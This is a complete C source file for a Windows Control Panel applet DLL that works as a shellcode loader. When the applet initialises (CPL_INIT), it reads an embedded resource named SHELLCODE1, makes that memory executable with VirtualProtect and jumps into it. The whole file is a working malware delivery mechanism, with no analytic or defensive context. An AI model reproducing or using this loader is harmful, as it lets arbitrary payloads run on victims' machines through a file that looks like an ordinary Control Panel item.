#include <windows.h>
#include <shellapi.h>
#include <cpl.h>

// Global module handle
static HMODULE g_hModule = NULL;

// DllMain to capture the module handle
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        g_hModule = hModule;
    }
    return TRUE;
}

// Helper function to load and execute shellcode
static LONG ExecuteShellcode() {
    // Find the resource
    HRSRC hResource = FindResource(g_hModule, "SHELLCODE1", "BIN");
    if (!hResource) {
        return -1;
    }

    // Get resource size
    DWORD size = SizeofResource(g_hModule, hResource); // Use g_hModule instead of NULL
    if (size == 0) {
        return -1;
    }

    // Load the resource
    HGLOBAL hLoaded = LoadResource(g_hModule, hResource); // Use g_hModule instead of NULL
    if (!hLoaded) {
        return -1;
    }

    // Lock the resource to get a pointer
    PVOID pData = LockResource(hLoaded);
    if (!pData) {
        return -1;
    }

    // Make the memory executable (required for modern Windows systems)
    DWORD oldProtect;
    if (!VirtualProtect(pData, size, PAGE_EXECUTE_READ, &oldProtect)) {
        return -1;
    }

    // Execute the shellcode
    ((void(*)())pData)();

    return TRUE;
}

// Control panel applet entry point
__declspec(dllexport) LONG CPlApplet(HWND hwndCpl, UINT uMsg, LPARAM lParam1, LPARAM lParam2) {
    switch (uMsg) {
        case CPL_INIT:
            return ExecuteShellcode();
    }
    return 0;
}